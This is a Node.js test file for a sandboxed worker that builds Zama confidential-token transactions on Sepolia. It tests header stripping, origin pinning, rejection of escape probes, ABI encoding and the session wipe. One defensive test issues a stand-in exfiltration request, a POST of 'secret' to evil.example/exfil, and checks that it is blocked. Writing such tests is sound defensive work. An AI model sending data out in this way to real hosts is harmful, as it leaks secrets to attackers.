import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import path from "node:path";
import readline from "node:readline";
import test from "node:test";
import { fileURLToPath } from "node:url";

import {
  REVIEWED_REGISTRIES,
  SELECTORS,
  createBrokerFetch,
  encodeDynamicBytes,
  prepareConfidentialTransfer,
  prepareDelegatedDecryption,
  prepareUnwrap,
  sanitizeOutboundHeaders,
} from "../src/worker.mjs";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const WORKER_PATH = path.resolve(__dirname, "../src/worker.mjs");

function startWorker() {
  const child = spawn(process.execPath, [WORKER_PATH], {
    stdio: ["pipe", "pipe", "pipe"],
  });
  const rl = readline.createInterface({ input: child.stdout, crlfDelay: Infinity });
  const listeners = new Set();
  rl.on("line", (line) => {
    const msg = JSON.parse(line);
    for (const fn of listeners) fn(msg);
  });

  let nextId = 1;
  async function call(op, params = {}, { onBroker = null, onSigner = null } = {}) {
    const id = nextId++;
    const opId = `test-op-${id}`;
    return await new Promise((resolve, reject) => {
      const handler = async (msg) => {
        if (msg.type === "broker_http") {
          if (!onBroker) {
            child.stdin.write(
              `${JSON.stringify({ type: "broker_http_reply", id: msg.id, error: { code: "offline", message: "no broker" } })}\n`
            );
            return;
          }
          try {
            const ok = await onBroker(msg);
            child.stdin.write(`${JSON.stringify({ type: "broker_http_reply", id: msg.id, ok })}\n`);
          } catch (err) {
            child.stdin.write(
              `${JSON.stringify({ type: "broker_http_reply", id: msg.id, error: { code: "broker_err", message: err.message } })}\n`
            );
          }
          return;
        }
        if (msg.type === "signer_request") {
          if (!onSigner) {
            child.stdin.write(
              `${JSON.stringify({ type: "signer_reply", id: msg.id, error: { code: "denied", message: "no signer" } })}\n`
            );
            return;
          }
          try {
            const ok = await onSigner(msg);
            child.stdin.write(`${JSON.stringify({ type: "signer_reply", id: msg.id, ok })}\n`);
          } catch (err) {
            child.stdin.write(
              `${JSON.stringify({ type: "signer_reply", id: msg.id, error: { code: "denied", message: err.message } })}\n`
            );
          }
          return;
        }
        if (msg.type === "reply" && msg.id === id) {
          listeners.delete(handler);
          if (msg.error) {
            const e = new Error(msg.error.message);
            e.code = msg.error.code;
            reject(e);
          } else {
            resolve(msg.ok);
          }
        }
      };
      listeners.add(handler);
      child.stdin.write(`${JSON.stringify({ type: "cmd", id, opId, op, params })}\n`);
    });
  }

  return {
    call,
    close: () => {
      rl.close();
      child.kill("SIGTERM");
    },
  };
}

function b64Json(obj) {
  return { status: 200, bodyBase64: Buffer.from(JSON.stringify(obj), "utf8").toString("base64") };
}

test("zama-worker strips telemetry & API keys, rejects escape probes, and returns Unknown observer without account", async (t) => {
  const w = startWorker();
  t.after(() => w.close());

  const meta = await w.call("sdk_metadata");
  assert.equal(meta.telemetry, "off");
  assert.equal(meta.storageMode, "memory_only");
  assert.equal(meta.zeroDirectSockets, true);
  assert.equal(meta.zeroPrivateKeysInWorker, true);

  // Worker NEVER forwards x-zama-sdk-* or x-api-key headers (host injects x-api-key only on verified relayer origin).
  const cleaned = sanitizeOutboundHeaders({
    "Content-Type": "application/json",
    "X-Zama-SDK-Version": "1.0",
    "x-api-key": "must-strip",
    Cookie: "a=b",
  });
  assert.deepEqual(cleaned, { "Content-Type": "application/json" });

  // Shipped worker exposes ZERO probe_direct_network or probe_disk_write escape ops.
  await assert.rejects(w.call("probe_direct_network", {}), (e) => e.code === "unknown_op");
  await assert.rejects(w.call("probe_disk_write", { path: "/tmp/x" }), (e) => e.code === "unknown_op");

  const wrapperHex = "1111111111111111111111111111111111111111";
  // 1. Revoked wrapper (isValid == false with non-zero address) MUST return "revoked".
  const revokedWord = `${"0".repeat(64)}${"0".repeat(24)}${wrapperHex}`;
  const revoked = await w.call(
    "verify_wrapper",
    {
      network: "sepolia",
      underlyingToken: "0x1c7D4B196Cb0C7B01d743Fbc6116a902379C7238",
      chainRpcUrl: "https://ethereum-sepolia-rpc.publicnode.com",
      fheRpcUrl: "https://ethereum-sepolia-rpc.publicnode.com",
    },
    { onBroker: () => b64Json({ jsonrpc: "2.0", id: 1, result: `0x${revokedWord}` }) }
  );
  assert.equal(revoked.verificationStatus, "revoked");
  assert.equal(revoked.isValid, false);

  // 2. Valid wrapper WITHOUT accountAddress MUST report honest "unknown" observer (never probing ZERO_ADDRESS -> noneDetected!).
  const validWord = `${"0".repeat(63)}1${"0".repeat(24)}${wrapperHex}`;
  const noAcct = await w.call(
    "verify_wrapper",
    {
      network: "sepolia",
      underlyingToken: "0x1c7D4B196Cb0C7B01d743Fbc6116a902379C7238",
      chainRpcUrl: "https://ethereum-sepolia-rpc.publicnode.com",
      fheRpcUrl: "https://ethereum-sepolia-rpc.publicnode.com",
    },
    { onBroker: () => b64Json({ jsonrpc: "2.0", id: 1, result: `0x${validWord}` }) }
  );
  assert.equal(noAcct.verificationStatus, "verifiedValid");
  assert.equal(noAcct.observerPolicy.state, "unknown");
  assert.equal(noAcct.observerPolicy.holderRevocable, false);

  // 3. Confidential transfer & unwrap FAIL CLOSED with fhe_sdk_not_installed when @zama-fhe/sdk is absent!
  await assert.rejects(
    w.call("prepare_confidential_transfer", {
      network: "sepolia",
      wrapperAddress: `0x${wrapperHex}`,
      sender: "0x2222222222222222222222222222222222222222",
      recipient: "0x3333333333333333333333333333333333333333",
      amountAtomic: "40000000",
    }),
    (e) => e.code === "fhe_sdk_not_installed"
  );
  await assert.rejects(
    w.call("prepare_unwrap", {
      network: "sepolia",
      wrapperAddress: `0x${wrapperHex}`,
      sender: "0x2222222222222222222222222222222222222222",
      recipient: "0x2222222222222222222222222222222222222222",
      amountAtomic: "25000000",
    }),
    (e) => e.code === "fhe_sdk_not_installed"
  );
});

test("Solidity ABI dynamic-bytes encoding (confidentialTransfer, unwrap, finalizeUnwrap) and lock_session wipe", async (t) => {
  const w = startWorker();
  t.after(() => w.close());

  const holder = "0x3333333333333333333333333333333333333333";
  const recipient = "0x4444444444444444444444444444444444444444";
  const wrapper = "0x1111111111111111111111111111111111111111";
  const handle = `0x${"dd".repeat(32)}`;
  const proof3Bytes = "0xabcdef";

  // Verify exact dynamic bytes encoding: length = 3, right-padded to 32 bytes.
  const encodedTail = encodeDynamicBytes(proof3Bytes);
  assert.equal(encodedTail.length, 128);
  assert.equal(encodedTail.slice(0, 64), "0".repeat(63) + "3");
  assert.equal(encodedTail.slice(64), "abcdef" + "0".repeat(58));

  // Verify confidentialTransfer(address,bytes32,bytes) passes real amount to TFHE encryptor & emits offset 0x60.
  let encryptedAmountSeen = null;
  const fakeEncryptor = async ({ amount }) => {
    encryptedAmountSeen = amount;
    return { handle, inputProof: proof3Bytes };
  };
  const sendPrep = await prepareConfidentialTransfer({
    network: "sepolia",
    wrapperAddress: wrapper,
    sender: holder,
    recipient,
    amountAtomic: "40000000",
    fheEncryptor: fakeEncryptor,
  });
  assert.equal(encryptedAmountSeen, 40000000n);
  const sendData = sendPrep.transaction.data;
  assert.equal(sendData.slice(0, 10), SELECTORS.confidentialTransfer);
  assert.equal(sendData.slice(10 + 64 * 2, 10 + 64 * 3), "0".repeat(62) + "60"); // head offset = 96
  assert.equal(sendData.slice(10 + 64 * 3), encodedTail);

  // Verify unwrap(address,address,bytes32,bytes) passes real amount to TFHE encryptor & emits offset 0x80.
  encryptedAmountSeen = null;
  const unwrapPrep = await prepareUnwrap({
    network: "sepolia",
    wrapperAddress: wrapper,
    sender: holder,
    recipient: holder,
    amountAtomic: "25000000",
    fheEncryptor: fakeEncryptor,
  });
  assert.equal(encryptedAmountSeen, 25000000n);
  const unwrapData = unwrapPrep.transaction.data;
  assert.equal(unwrapData.slice(0, 10), SELECTORS.unwrap);
  assert.equal(unwrapData.slice(10 + 64 * 3, 10 + 64 * 4), "0".repeat(62) + "80"); // head offset = 128
  assert.equal(unwrapData.slice(10 + 64 * 4), encodedTail);

  // Verify finalizeUnwrap(bytes32,uint64,bytes) emits offset 0x60 + length + right-padded decryptionProof.
  const fin = await w.call(
    "check_and_prepare_finalize_unwrap",
    {
      network: "sepolia",
      wrapperAddress: wrapper,
      burntAmountHandle: handle,
      relayerUrl: "https://relayer.testnet.zama.org",
    },
    {
      onBroker: () => b64Json({ ready: true, cleartextAmountAtomic: "25000000", decryptionProof: "0xbeef" }),
    }
  );
  assert.equal(fin.phase, "readyToFinish");
  const finData = fin.transaction.data;
  assert.equal(finData.slice(0, 10), SELECTORS.finalizeUnwrap);
  assert.equal(finData.slice(10, 10 + 64), handle.slice(2));
  assert.equal(BigInt(`0x${finData.slice(10 + 64, 10 + 128)}`), 25000000n);
  assert.equal(finData.slice(10 + 128, 10 + 192), "0".repeat(62) + "60");
  assert.equal(finData.slice(10 + 192), encodeDynamicBytes("0xbeef"));

  // GenericSigner reveal_balance stores in RAM only and wipes completely on lock_session.
  const revealed = await w.call(
    "reveal_balance",
    {
      network: "sepolia",
      wrapperAddress: wrapper,
      fheRpcUrl: "https://ethereum-sepolia-rpc.publicnode.com",
      relayerUrl: "https://relayer.testnet.zama.org",
    },
    {
      onSigner: (req) => {
        if (req.action === "get_address") return { address: holder };
        if (req.action === "sign_typed_data") return { signature: `0x${"ab".repeat(65)}` };
        throw new Error(`unexpected signer action ${req.action}`);
      },
      onBroker: (req) => {
        for (const k of Object.keys(req.headers || {})) {
          assert.notEqual(k.toLowerCase(), "x-api-key");
          assert.ok(!k.toLowerCase().startsWith("x-zama-sdk-"));
        }
        if (req.role === "zama_fhe_rpc") return b64Json({ jsonrpc: "2.0", id: 1, result: `0x${"cc".repeat(32)}` });
        return b64Json({ clearAmountAtomic: "40000000" });
      },
    }
  );
  assert.equal(revealed.clearAmountAtomic, "40000000");
  assert.equal((await w.call("sdk_metadata")).cachedEntries, 1);
  const locked = await w.call("lock_session");
  assert.equal(locked.locked, true);
  assert.equal(locked.cachedEntries, 0);
});

test("createBrokerFetch bridges @zama-fhe/sdk through brokerHttp, pins origins, and strips telemetry/API keys", async () => {
  const seen = [];
  const brokerFetch = createBrokerFetch({
    brokerHttp: async (req) => {
      seen.push(req);
      return {
        status: 200,
        bodyBase64: Buffer.from(JSON.stringify({ ok: true, role: req.role }), "utf8").toString("base64"),
      };
    },
    opId: "op_sdk_fetch_1",
    relayerUrl: "https://relayer.testnet.zama.org",
    fheRpcUrl: "https://ethereum-sepolia-rpc.publicnode.com",
  });

  // 1. Relayer origin routes as zama_relayer with telemetry & x-api-key stripped.
  const relResp = await brokerFetch("https://relayer.testnet.zama.org/v1/input-proof", {
    method: "POST",
    headers: {
      "Content-Type": "application/json",
      "X-Zama-SDK-Version": "0.9.0",
      "x-api-key": "worker-spoofed",
      Cookie: "sid=bad",
    },
    body: JSON.stringify({ handle: "0x01" }),
  });
  assert.equal(relResp.ok, true);
  assert.equal((await relResp.json()).role, "zama_relayer");
  assert.equal(seen[0].role, "zama_relayer");
  assert.equal(seen[0].headers["X-Zama-SDK-Version"], undefined);
  assert.equal(seen[0].headers["x-api-key"], undefined);
  assert.equal(seen[0].headers.Cookie, undefined);

  // 2. FHE RPC origin routes as zama_fhe_rpc.
  const fheResp = await brokerFetch("https://ethereum-sepolia-rpc.publicnode.com", {
    method: "POST",
    body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "eth_blockNumber", params: [] }),
  });
  assert.equal(fheResp.status, 200);
  assert.equal((await fheResp.json()).role, "zama_fhe_rpc");

  // 3. Unpinned external origin is rejected fail-closed before touching brokerHttp.
  await assert.rejects(
    () => brokerFetch("https://evil.example/exfil", { method: "POST", body: "secret" }),
    (err) => err?.code === "disallowed_sdk_fetch_origin"
  );
  assert.equal(seen.length, 2);
});

test("prepareDelegatedDecryption encodes Zama ACL grant/revoke ABI and rejects invalid bounds", async (t) => {
  const w = startWorker();
  t.after(() => w.close());

  const wrapper = "0x1111111111111111111111111111111111111111";
  const delegate = "0x5555555555555555555555555555555555555555";
  const futureExp = Math.floor(Date.now() / 1000) + 7 * 86400;

  // 1. Grant targets reviewed Sepolia ACL_HOST with exact 100-byte calldata.
  const grant = await w.call("prepare_delegated_decryption", {
    network: "sepolia",
    wrapperAddress: wrapper,
    delegateAddress: delegate,
    expirationDateUnix: futureExp,
    revoke: false,
  });
  assert.equal(grant.kind, "grantDecryption");
  assert.equal(grant.transaction.to, REVIEWED_REGISTRIES.sepolia.aclContract);
  assert.equal(grant.transaction.data.slice(0, 10), SELECTORS.delegateForUserDecryption);
  assert.equal(grant.transaction.data.length, 2 + 200); // 100 bytes
  assert.equal(grant.transaction.data.slice(10 + 24, 10 + 64), delegate.slice(2).toLowerCase());
  assert.equal(grant.transaction.data.slice(10 + 64 + 24, 10 + 128), wrapper.slice(2).toLowerCase());
  assert.equal(BigInt(`0x${grant.transaction.data.slice(10 + 128)}`), BigInt(futureExp));

  // 2. Revoke targets reviewed Sepolia ACL_HOST with exact 68-byte calldata.
  const revoke = await w.call("prepare_delegated_decryption", {
    network: "sepolia",
    wrapperAddress: wrapper,
    delegateAddress: delegate,
    revoke: true,
  });
  assert.equal(revoke.kind, "revokeDecryption");
  assert.equal(revoke.transaction.to, REVIEWED_REGISTRIES.sepolia.aclContract);
  assert.equal(revoke.transaction.data.slice(0, 10), SELECTORS.revokeDelegationForUserDecryption);
  assert.equal(revoke.transaction.data.length, 2 + 136); // 68 bytes

  // 3. Past expiry and delegate == wrapper fail closed!
  assert.throws(
    () =>
      prepareDelegatedDecryption({
        network: "sepolia",
        wrapperAddress: wrapper,
        delegateAddress: delegate,
        expirationDateUnix: 1000,
        revoke: false,
      }),
    /strictly in the future/
  );
  assert.throws(
    () =>
      prepareDelegatedDecryption({
        network: "sepolia",
        wrapperAddress: wrapper,
        delegateAddress: wrapper,
        expirationDateUnix: futureExp,
        revoke: false,
      }),
    /cannot equal/
  );
});
